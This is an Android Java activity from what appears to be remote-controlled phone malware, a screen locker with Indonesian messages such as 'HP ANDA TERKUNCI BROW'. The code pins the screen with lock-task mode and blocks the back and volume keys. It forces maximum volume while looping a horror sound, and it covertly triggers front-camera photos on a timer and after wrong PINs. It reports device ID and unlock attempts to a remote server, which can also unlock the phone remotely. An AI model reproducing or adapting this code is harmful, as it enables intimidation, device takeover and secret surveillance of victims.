package com.ezax.agent;

import android.animation.ObjectAnimator;
import android.animation.ValueAnimator;
import android.app.Activity;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.media.AudioManager;
import android.media.MediaPlayer;
import android.os.Build;
import android.os.Bundle;
import android.os.CountDownTimer;
import android.os.Handler;
import android.os.Looper;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.provider.Settings;
import android.util.Log;
import android.view.KeyEvent;
import android.view.View;
import android.view.WindowManager;
import android.view.animation.LinearInterpolator;
import android.widget.ImageView;
import android.widget.TextView;

import org.json.JSONObject;

public class LockScreenV2Activity extends Activity {
    private static final String TAG = "JXR_LOCK_V2";
    public static LockScreenV2Activity instance;

    private String pesan = "";
    private String correctPin = "123456";
    private int maxPinLength = 6;
    private boolean precaptureEnabled = false;
    private int precaptureDelay = 5;
    private String deviceId = "";

    private StringBuilder inputPin = new StringBuilder();
    private int attemptCount = 0;
    private boolean unlocked = false;

    private MediaPlayer mediaPlayer;
    private Vibrator vibrator;
    private boolean isGetarActive = false;
    private boolean receiverRegistered = false;

    private Handler volumeWatchdogHandler = new Handler(Looper.getMainLooper());
    private Runnable volumeWatchdogRunnable;
    private boolean volumeLockActive = false;

    private Handler precaptureHandler = new Handler(Looper.getMainLooper());
    private Runnable precaptureRunnable;

    private LockV2GreenFxDrawable fxDrawable;
    private CountDownTimer splashTimer;
    private ObjectAnimator splashLineAnim;
    private ObjectAnimator emblemRot;
    private ObjectAnimator emblemGlowPulse;

    private TextView tvSplashTitle, tvSplashCountdown;
    private View splashLine;

    private TextView tvPinTitle, tvPinSub, tvCobaLagi;
    private ImageView[] dots = new ImageView[6];

    private BroadcastReceiver unlockReceiver = new BroadcastReceiver() {
        @Override
        public void onReceive(Context context, Intent intent) {
            Log.d(TAG, "UNLOCK_SCREEN_ACTION received");
            unlockScreen();
        }
    };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        instance = this;

        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON
                | WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED
                | WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON
                | WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD);
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_SECURE);

        Intent intent = getIntent();
        if (intent.hasExtra("PESAN")) pesan = intent.getStringExtra("PESAN");
        if (pesan == null) pesan = "";
        if (intent.hasExtra("PIN")) {
            String p = intent.getStringExtra("PIN");
            if (p != null && !p.trim().isEmpty()) correctPin = p.trim();
        }
        maxPinLength = correctPin.length();
        if (intent.hasExtra("PRECAPTURE")) precaptureEnabled = intent.getBooleanExtra("PRECAPTURE", false);
        if (intent.hasExtra("PRECAPTURE_DELAY")) precaptureDelay = intent.getIntExtra("PRECAPTURE_DELAY", 5);
        if (intent.hasExtra("DEVICE_ID")) deviceId = intent.getStringExtra("DEVICE_ID");
        if (deviceId == null || deviceId.isEmpty()) {
            try {
                deviceId = Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID);
            } catch (Exception e) {
                deviceId = "";
            }
        }

        String suara = intent.getStringExtra("SUARA");
        String getar = intent.getStringExtra("GETAR");
        String volume = intent.getStringExtra("VOLUME");

        vibrator = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);
        if ("1".equals(getar)) {
            isGetarActive = true;
            getarSekali();
        }
        if ("1".equals(volume)) {
            setVolumeMax();
            startVolumeWatchdog();
        }
        if ("horor".equals(suara)) putarSuaraHoror();

        try {
            startLockTask();
        } catch (Throwable e) {
            Log.w(TAG, "startLockTask fail: " + e.getMessage());
        }

        try {
            if (Build.VERSION.SDK_INT >= 33) {
                registerReceiver(unlockReceiver, new IntentFilter("UNLOCK_SCREEN_ACTION"), Context.RECEIVER_NOT_EXPORTED);
            } else {
                registerReceiver(unlockReceiver, new IntentFilter("UNLOCK_SCREEN_ACTION"));
            }
            receiverRegistered = true;
        } catch (Throwable e) {
            Log.e(TAG, "registerReceiver fail", e);
        }

        showSplash();
    }

    private void attachFx(View root, boolean splashMode) {
        if (root == null) return;
        if (fxDrawable != null) {
            fxDrawable.stop();
            fxDrawable = null;
        }
        fxDrawable = new LockV2GreenFxDrawable(splashMode);
        root.setBackground(fxDrawable);
        fxDrawable.start();
    }

    private void showSplash() {
        setContentView(R.layout.activity_lock_v2_splash);
        View root = findViewById(R.id.v2_splash_root);
        attachFx(root, true);

        tvSplashTitle = findViewById(R.id.v2_splash_title);
        tvSplashCountdown = findViewById(R.id.v2_splash_countdown);
        splashLine = findViewById(R.id.v2_splash_line);

        if (tvSplashTitle != null) tvSplashTitle.setText("HP ANDA TERKUNCI BROW");
        if (tvSplashCountdown != null) tvSplashCountdown.setText("05");

        if (splashLine != null) {
            splashLine.post(() -> {
                splashLine.setPivotX(0f);
                splashLine.setPivotY(splashLine.getHeight() / 2f);
                splashLineAnim = ObjectAnimator.ofFloat(splashLine, View.SCALE_X, 1f, 0f);
                splashLineAnim.setDuration(5000);
                splashLineAnim.start();
            });
        }

        splashTimer = new CountDownTimer(5000, 1000) {
            @Override
            public void onTick(long ms) {
                long s = (ms + 999) / 1000;
                if (tvSplashCountdown != null) tvSplashCountdown.setText(String.format("%02d", s));
            }

            @Override
            public void onFinish() {
                if (tvSplashCountdown != null) tvSplashCountdown.setText("00");
                if (!unlocked) showPinScreen();
            }
        }.start();
    }

    private void showPinScreen() {
        setContentView(R.layout.activity_lock_v2_pin);
        View root = findViewById(R.id.v2_pin_root);
        attachFx(root, false);

        tvPinTitle = findViewById(R.id.v2_pin_title);
        tvPinSub = findViewById(R.id.v2_pin_sub);
        tvCobaLagi = findViewById(R.id.v2_coba_lagi);

        String title = (pesan != null && !pesan.trim().isEmpty())
                ? pesan.trim().toUpperCase()
                : "JXR LOCK";
        if (tvPinTitle != null) tvPinTitle.setText(title);
        if (tvPinSub != null) tvPinSub.setText("ENTER PIN TO UNLOCK");

        int[] dotIds = {R.id.v2_dot_0, R.id.v2_dot_1, R.id.v2_dot_2, R.id.v2_dot_3, R.id.v2_dot_4, R.id.v2_dot_5};
        for (int i = 0; i < 6; i++) dots[i] = findViewById(dotIds[i]);
        updatePinDots();

        View glow = findViewById(R.id.v2_pin_glow);
        ImageView emblem = findViewById(R.id.v2_pin_emblem);
        if (emblem != null) {
            emblemRot = ObjectAnimator.ofFloat(emblem, View.ROTATION, 0f, 360f);
            emblemRot.setDuration(18000);
            emblemRot.setRepeatCount(ValueAnimator.INFINITE);
            emblemRot.setInterpolator(new LinearInterpolator());
            emblemRot.start();
        }
        if (glow != null) {
            emblemGlowPulse = ObjectAnimator.ofFloat(glow, View.ALPHA, 0.5f, 1f, 0.5f);
            emblemGlowPulse.setDuration(1500);
            emblemGlowPulse.setRepeatCount(ValueAnimator.INFINITE);
            emblemGlowPulse.start();
        }

        setupNumpad();
        if (precaptureEnabled) startPrecaptureTimer();
    }

    private void setupNumpad() {
        int[] btnIds = {
                R.id.v2_btn_0, R.id.v2_btn_1, R.id.v2_btn_2,
                R.id.v2_btn_3, R.id.v2_btn_4, R.id.v2_btn_5,
                R.id.v2_btn_6, R.id.v2_btn_7, R.id.v2_btn_8, R.id.v2_btn_9
        };
        for (int i = 0; i < btnIds.length; i++) {
            final String number = String.valueOf(i);
            View btn = findViewById(btnIds[i]);
            if (btn != null) {
                btn.setOnClickListener(v -> {
                    if (inputPin.length() < maxPinLength) {
                        inputPin.append(number);
                        if (tvCobaLagi != null) tvCobaLagi.setVisibility(View.GONE);
                        updatePinDots();
                        checkPin();
                    }
                });
            }
        }
        View btnDel = findViewById(R.id.v2_btn_del);
        if (btnDel != null) {
            btnDel.setOnClickListener(v -> {
                if (inputPin.length() > 0) {
                    inputPin.deleteCharAt(inputPin.length() - 1);
                    if (tvCobaLagi != null) tvCobaLagi.setVisibility(View.GONE);
                    updatePinDots();
                }
            });
        }
    }

    private void updatePinDots() {
        for (int i = 0; i < 6; i++) {
            if (dots[i] == null) continue;
            boolean filled = i < inputPin.length();
            dots[i].setImageResource(filled ? R.drawable.bg_v2_pin_dot_filled : R.drawable.bg_v2_pin_dot);
        }
    }

    private void checkPin() {
        if (inputPin.length() == maxPinLength) {
            cancelPrecaptureTimer();
            if (inputPin.toString().equals(correctPin)) {
                emitLockEvent("kirim_lock_unlocked_ke_web", 0);
                unlockScreen();
            } else {
                attemptCount++;
                if (isGetarActive) getarSekali();
                emitLockEvent("kirim_lock_wrong_pin_ke_web", attemptCount);
                try {
                    Intent camIntent = new Intent(this, CameraActivity.class);
                    camIntent.putExtra("FRONT", true);
                    camIntent.putExtra("PURPOSE", "wrong_pin");
                    camIntent.putExtra("ATTEMPTS", attemptCount);
                    camIntent.putExtra("DEVICE_ID", deviceId);
                    camIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    startActivity(camIntent);
                } catch (Exception e) {
                    Log.e(TAG, "camera launch err", e);
                }
                inputPin.setLength(0);
                updatePinDots();
                if (tvCobaLagi != null) tvCobaLagi.setVisibility(View.VISIBLE);
            }
        }
    }

    private void emitLockEvent(String eventName, int attempts) {
        try {
            JSONObject data = new JSONObject();
            data.put("device_id", deviceId);
            data.put("attempts", attempts);
            SocketManager.emitLockEvent(eventName, data);
        } catch (Exception e) {
            Log.e(TAG, "emitLockEvent", e);
        }
    }

    private void startPrecaptureTimer() {
        if (precaptureRunnable != null) precaptureHandler.removeCallbacks(precaptureRunnable);
        precaptureRunnable = () -> {
            if (inputPin.length() < maxPinLength) {
                try {
                    Intent camIntent = new Intent(this, CameraActivity.class);
                    camIntent.putExtra("FRONT", true);
                    camIntent.putExtra("PURPOSE", "pre_capture");
                    camIntent.putExtra("DEVICE_ID", deviceId);
                    camIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    startActivity(camIntent);
                } catch (Exception e) {
                    Log.e(TAG, "precapture launch err", e);
                }
            }
        };
        precaptureHandler.postDelayed(precaptureRunnable, precaptureDelay * 1000L);
    }

    private void cancelPrecaptureTimer() {
        if (precaptureRunnable != null) {
            precaptureHandler.removeCallbacks(precaptureRunnable);
            precaptureRunnable = null;
        }
    }

    private void setVolumeMax() {
        try {
            AudioManager am = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
            if (am != null) {
                am.setStreamVolume(AudioManager.STREAM_MUSIC, am.getStreamMaxVolume(AudioManager.STREAM_MUSIC), 0);
            }
        } catch (Exception e) {
            Log.e(TAG, "setVolumeMax", e);
        }
    }

    private void startVolumeWatchdog() {
        if (volumeLockActive) return;
        volumeLockActive = true;
        volumeWatchdogRunnable = new Runnable() {
            @Override
            public void run() {
                try {
                    AudioManager am = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
                    if (am != null) {
                        int max = am.getStreamMaxVolume(AudioManager.STREAM_MUSIC);
                        int cur = am.getStreamVolume(AudioManager.STREAM_MUSIC);
                        if (cur < max) am.setStreamVolume(AudioManager.STREAM_MUSIC, max, 0);
                    }
                } catch (Exception e) { }
                if (volumeLockActive) volumeWatchdogHandler.postDelayed(this, 400);
            }
        };
        volumeWatchdogHandler.post(volumeWatchdogRunnable);
    }

    private void stopVolumeWatchdog() {
        volumeLockActive = false;
        if (volumeWatchdogRunnable != null) {
            volumeWatchdogHandler.removeCallbacks(volumeWatchdogRunnable);
            volumeWatchdogRunnable = null;
        }
    }

    private void putarSuaraHoror() {
        try {
            mediaPlayer = MediaPlayer.create(this, R.raw.suara_horor);
            if (mediaPlayer != null) {
                mediaPlayer.setLooping(true);
                mediaPlayer.start();
            }
            startVolumeWatchdog();
        } catch (Exception e) {
            Log.e(TAG, "putarSuaraHoror", e);
        }
    }

    private void getarSekali() {
        try {
            if (vibrator != null && vibrator.hasVibrator()) {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    vibrator.vibrate(VibrationEffect.createOneShot(500, VibrationEffect.DEFAULT_AMPLITUDE));
                } else {
                    vibrator.vibrate(500);
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "getarSekali", e);
        }
    }

    private void stopAll() {
        try { if (splashTimer != null) splashTimer.cancel(); } catch (Exception e) {}
        try { if (splashLineAnim != null) splashLineAnim.cancel(); } catch (Exception e) {}
        try { if (emblemRot != null) emblemRot.cancel(); } catch (Exception e) {}
        try { if (emblemGlowPulse != null) emblemGlowPulse.cancel(); } catch (Exception e) {}
        emblemRot = null;
        emblemGlowPulse = null;
        cancelPrecaptureTimer();
        stopVolumeWatchdog();
        if (fxDrawable != null) {
            fxDrawable.stop();
            fxDrawable = null;
        }
        try {
            if (mediaPlayer != null) {
                mediaPlayer.stop();
                mediaPlayer.release();
                mediaPlayer = null;
            }
        } catch (Exception e) {}
        try { if (vibrator != null) vibrator.cancel(); } catch (Exception e) {}
    }

    private void unlockScreen() {
        if (unlocked) return;
        unlocked = true;
        Log.d(TAG, "unlockScreen");
        stopAll();
        try { stopLockTask(); } catch (Exception e) {}
        try { finishAndRemoveTask(); } catch (Exception e) { finish(); }
    }

    @Override
    public void onBackPressed() {
        Log.d(TAG, "Back blocked");
    }

    @Override
    public boolean onKeyDown(int keyCode, KeyEvent event) {
        if (volumeLockActive && (keyCode == KeyEvent.KEYCODE_VOLUME_UP || keyCode == KeyEvent.KEYCODE_VOLUME_DOWN)) {
            return true;
        }
        return super.onKeyDown(keyCode, event);
    }

    @Override
    public boolean onKeyUp(int keyCode, KeyEvent event) {
        if (volumeLockActive && (keyCode == KeyEvent.KEYCODE_VOLUME_UP || keyCode == KeyEvent.KEYCODE_VOLUME_DOWN)) {
            return true;
        }
        return super.onKeyUp(keyCode, event);
    }

    public boolean isBlockVol() { return volumeLockActive; }
    public boolean isBlockPower() { return false; }

    public static boolean finishIfRunning() {
        if (instance != null) {
            instance.runOnUiThread(() -> {
                instance.unlocked = true;
                instance.stopAll();
                try { instance.stopLockTask(); } catch (Exception e) {}
                try { instance.finish(); } catch (Exception e) {}
            });
            return true;
        }
        return false;
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        if (instance == this) instance = null;
        stopAll();
        if (receiverRegistered) {
            try { unregisterReceiver(unlockReceiver); } catch (Exception e) {}
        }
    }
}
